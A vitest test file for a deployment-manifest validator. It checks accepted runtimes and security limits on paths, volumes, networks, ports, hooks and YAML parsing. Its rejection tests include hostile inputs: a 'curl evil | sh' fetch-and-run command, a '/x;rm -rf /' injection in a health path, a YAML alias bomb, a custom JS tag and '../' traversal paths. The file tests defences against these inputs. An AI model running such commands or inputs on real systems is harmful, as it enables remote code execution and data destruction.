import { describe, expect, it } from 'vitest'
import {
  MANIFEST_MAX_BYTES,
  normalizeRepoPath,
  parseManifest,
  parseMemoryMb,
  validateManifest,
  validateVolumeTarget,
  type CheckPath
} from '../server/utils/runtime/manifest'

/** Every repo path exists as a file, except folders listed here. */
function fakeRepo(dirs: string[] = ['.'], missing: string[] = [], outside: string[] = []): CheckPath {
  return (rel) => {
    if (outside.includes(rel)) return 'outside'
    if (missing.includes(rel)) return 'missing'
    return dirs.includes(rel) ? 'dir' : 'file'
  }
}

const docker = (svc: Record<string, unknown> = {}) => ({
  version: 1,
  runtime: 'docker',
  services: { web: { public: true, port: 8080, ...svc } }
})

function errorPaths(raw: unknown, check: CheckPath = fakeRepo()): string[] {
  const r = validateManifest(raw, check)
  return r.ok ? [] : r.errors.map((e) => e.path)
}

describe('manifest: valid files', () => {
  it('accepts a minimal docker manifest with defaults', () => {
    const r = validateManifest(docker(), fakeRepo())
    expect(r.ok).toBe(true)
    if (!r.ok) return
    const web = r.manifest.services[0]!
    expect(web.build).toEqual({ context: '.', dockerfile: 'Dockerfile', target: null, args: {} })
    expect(web.health.timeout).toBe(60)
    expect(web.public).toBe(true)
  })

  it('accepts a compose manifest with hooks and cron', () => {
    const r = parseManifest(
      [
        'version: 1',
        'runtime: compose',
        'services:',
        '  web: { public: true, port: 3000, env: [app], resources: { memory: 512m, cpus: 0.5 } }',
        '  worker: { command: [node, worker.js], env: [app] }',
        'hooks:',
        '  preSwitch: [{ service: web, run: [npm, run, migrate] }]',
        'cron:',
        '  - { name: cleanup, schedule: "*/15  * * * *", service: worker, run: [node, cleanup.js] }'
      ].join('\n'),
      fakeRepo()
    )
    expect(r.ok).toBe(true)
    if (!r.ok) return
    expect(r.manifest.services.map((s) => s.name)).toEqual(['web', 'worker'])
    expect(r.manifest.services[0]!.resources).toEqual({ memoryMb: 512, cpus: 0.5 })
    expect(r.manifest.cron[0]!.schedule).toBe('*/15 * * * *')
    expect(r.manifest.hooks.preSwitch[0]!.timeout).toBe(120)
  })

  it('accepts a static manifest without services', () => {
    const r = validateManifest(
      { version: 1, runtime: 'static', static: { build: 'npm ci && npm run build', output: 'dist', spa: true } },
      fakeRepo(['.', 'dist'])
    )
    expect(r.ok).toBe(true)
  })

  it('accepts an image manifest without tag', () => {
    const r = validateManifest(
      { version: 1, runtime: 'image', services: { api: { image: 'ghcr.io/owner/api', public: true, port: 8000 } } },
      fakeRepo()
    )
    expect(r.ok).toBe(true)
  })
})

describe('manifest: security limits (one test per rule)', () => {
  it('rejects keys outside the spec (privileged, cap_add, network_mode, pid, devices…)', () => {
    for (const key of ['privileged', 'cap_add', 'network_mode', 'pid', 'devices', 'user', 'ports']) {
      expect(errorPaths(docker({ [key]: true }))).toContain(`services.web.${key}`)
    }
  })

  it('rejects unknown top-level keys', () => {
    expect(errorPaths({ ...docker(), x_include: 'docker-compose.yml' })).toContain('x_include')
  })

  it('rejects an absolute build context', () => {
    expect(errorPaths(docker({ build: { context: '/etc' } }))).toContain('services.web.build.context')
  })

  it('rejects a build context that leaves the repo with ..', () => {
    expect(errorPaths(docker({ build: { context: '../other-site' } }))).toContain('services.web.build.context')
  })

  it('rejects a Dockerfile path that leaves the repo', () => {
    expect(errorPaths(docker({ build: { dockerfile: '../../Dockerfile' } }))).toContain('services.web.build.dockerfile')
  })

  it('rejects a path that resolves outside the repo through a symlink', () => {
    expect(errorPaths(docker(), fakeRepo(['.'], [], ['Dockerfile']))).toContain('services.web.build.dockerfile')
  })

  it('rejects a missing Dockerfile', () => {
    expect(errorPaths(docker(), fakeRepo(['.'], ['Dockerfile']))).toContain('services.web.build.dockerfile')
  })

  it('rejects volumes on host paths (only a named volume → container path)', () => {
    expect(errorPaths(docker({ volumes: { data: 'relative/path' } }))).toContain('services.web.volumes.data')
  })

  it('rejects volume targets under /proc, /sys, /dev and over /', () => {
    expect(validateVolumeTarget('/proc/self')).not.toBeNull()
    expect(validateVolumeTarget('/sys')).not.toBeNull()
    expect(validateVolumeTarget('/dev/sda')).not.toBeNull()
    expect(validateVolumeTarget('/')).not.toBeNull()
    expect(validateVolumeTarget('/app/../etc')).not.toBeNull()
    expect(validateVolumeTarget('/var/lib/data')).toBeNull()
  })

  it('limits the number of volumes per service', () => {
    const volumes = Object.fromEntries(Array.from({ length: 6 }, (_, i) => [`v${i}`, `/data/${i}`]))
    expect(errorPaths(docker({ volumes }))).toContain('services.web.volumes')
  })

  it('allows only the dpanel-api network', () => {
    expect(errorPaths(docker({ networks: ['host'] }))).toContain('services.web.networks.0')
    expect(errorPaths(docker({ networks: ['bridge'] }))).toContain('services.web.networks.0')
    const ok = validateManifest(docker({ networks: ['dpanel-api'] }), fakeRepo())
    expect(ok.ok).toBe(true)
    expect(ok.warnings.length).toBe(1)
  })

  it('rejects an image with a tag or digest (the deploy request gives the tag)', () => {
    const img = (image: string) => ({
      version: 1,
      runtime: 'image',
      services: { api: { image, public: true, port: 80 } }
    })
    expect(errorPaths(img('ghcr.io/owner/api:latest'))).toContain('services.api.image')
    expect(errorPaths(img('ghcr.io/owner/api@sha256:abc'))).toContain('services.api.image')
    expect(errorPaths(img('nginx'))).toContain('services.api.image')
  })

  it('does not allow build for runtime image or image for runtime docker', () => {
    expect(
      errorPaths({ version: 1, runtime: 'image', services: { api: { build: {}, image: 'ghcr.io/o/a', public: true, port: 80 } } })
    ).toContain('services.api.build')
    expect(errorPaths(docker({ image: 'ghcr.io/o/a' }))).toContain('services.web.image')
  })

  it('limits the number of services', () => {
    const services = Object.fromEntries(
      Array.from({ length: 7 }, (_, i) => [`s${i}`, i === 0 ? { public: true, port: 80 } : {}])
    )
    expect(errorPaths({ version: 1, runtime: 'compose', services })).toContain('services')
  })

  it('requires exactly one service for runtime docker', () => {
    expect(
      errorPaths({ version: 1, runtime: 'docker', services: { a: { public: true, port: 80 }, b: {} } })
    ).toContain('services')
  })

  it('requires exactly one public service', () => {
    expect(errorPaths({ version: 1, runtime: 'compose', services: { a: { port: 80 }, b: {} } })).toContain('services')
    expect(
      errorPaths({ version: 1, runtime: 'compose', services: { a: { public: true, port: 80 }, b: { public: true, port: 81 } } })
    ).toContain('services')
  })

  it('rejects invalid service names', () => {
    expect(errorPaths({ version: 1, runtime: 'docker', services: { 'Web!': { public: true, port: 80 } } })).toContain(
      'services.Web!'
    )
  })

  it('rejects ports outside 1-65535', () => {
    expect(errorPaths(docker({ port: 0 }))).toContain('services.web.port')
    expect(errorPaths(docker({ port: 70000 }))).toContain('services.web.port')
  })

  it('rejects memory below 16m and invalid cpus', () => {
    expect(errorPaths(docker({ resources: { memory: '8m' } }))).toContain('services.web.resources.memory')
    expect(errorPaths(docker({ resources: { cpus: 0 } }))).toContain('services.web.resources.cpus')
    expect(errorPaths(docker({ resources: { cpus: 65 } }))).toContain('services.web.resources.cpus')
  })

  it('rejects health paths with unsafe characters', () => {
    expect(errorPaths(docker({ health: { path: '/x;rm -rf /' } }))).toContain('services.web.health.path')
  })

  it('limits hook timeouts and requires a known service', () => {
    const base = { ...docker(), hooks: { preSwitch: [{ service: 'nope', run: ['true'], timeout: 5000 }] } }
    const paths = errorPaths(base)
    expect(paths).toContain('hooks.preSwitch.0.service')
    expect(paths).toContain('hooks.preSwitch.0.timeout')
  })

  it('takes commands as arrays only (no shell string)', () => {
    expect(errorPaths(docker({ command: 'sh -c "curl evil | sh"' }))).toContain('services.web.command')
  })

  it('limits cron jobs and validates schedules', () => {
    const job = (i: number) => ({ name: `j${i}`, schedule: '* * * * *', service: 'web', run: ['true'] })
    expect(errorPaths({ ...docker(), cron: Array.from({ length: 11 }, (_, i) => job(i)) })).toContain('cron')
    expect(errorPaths({ ...docker(), cron: [{ ...job(0), schedule: '61 * * * *' }] })).toContain('cron.0.schedule')
  })

  it('does not allow hooks, cron or services for runtime static', () => {
    const paths = errorPaths({ version: 1, runtime: 'static', services: {}, hooks: {}, cron: [] })
    expect(paths).toEqual(expect.arrayContaining(['services', 'hooks', 'cron']))
  })

  it('rejects files larger than 64 KB', () => {
    const r = parseManifest(`# ${'x'.repeat(MANIFEST_MAX_BYTES)}\nversion: 1`)
    expect(r.ok).toBe(false)
  })

  it('rejects duplicate YAML keys', () => {
    const r = parseManifest('version: 1\nruntime: docker\nruntime: static\n')
    expect(r.ok).toBe(false)
  })

  it('rejects custom YAML tags', () => {
    const r = parseManifest('version: 1\nruntime: !!js/function "x"\n')
    expect(r.ok).toBe(false)
  })

  it('rejects a YAML alias bomb', () => {
    const lines = ['a: &a ["x","x","x","x","x","x","x","x","x"]']
    for (let i = 0; i < 8; i++) {
      const prev = String.fromCharCode(97 + i)
      const next = String.fromCharCode(98 + i)
      lines.push(`${next}: &${next} [*${prev},*${prev},*${prev},*${prev},*${prev},*${prev},*${prev},*${prev},*${prev}]`)
    }
    const r = parseManifest(lines.join('\n'))
    expect(r.ok).toBe(false)
  })

  it('rejects an unknown runtime and version', () => {
    expect(errorPaths({ version: 2, runtime: 'kubernetes' })).toEqual(expect.arrayContaining(['version', 'runtime']))
  })
})

describe('manifest helpers', () => {
  it('normalizes repo paths', () => {
    expect(normalizeRepoPath('./app/')).toBe('app')
    expect(normalizeRepoPath('.')).toBe('.')
    expect(normalizeRepoPath('a/../b')).toBe('b')
    expect(normalizeRepoPath('a/../../b')).toBeNull()
    expect(normalizeRepoPath('/abs')).toBeNull()
    expect(normalizeRepoPath('C:/win')).toBeNull()
    expect(normalizeRepoPath('~/home')).toBeNull()
    expect(normalizeRepoPath('a\\b')).toBeNull()
  })

  it('parses memory sizes', () => {
    expect(parseMemoryMb('256m')).toBe(256)
    expect(parseMemoryMb('1g')).toBe(1024)
    expect(parseMemoryMb('1.5G')).toBe(1536)
    expect(parseMemoryMb('256')).toBeNull()
    expect(parseMemoryMb('1t')).toBeNull()
  })
})
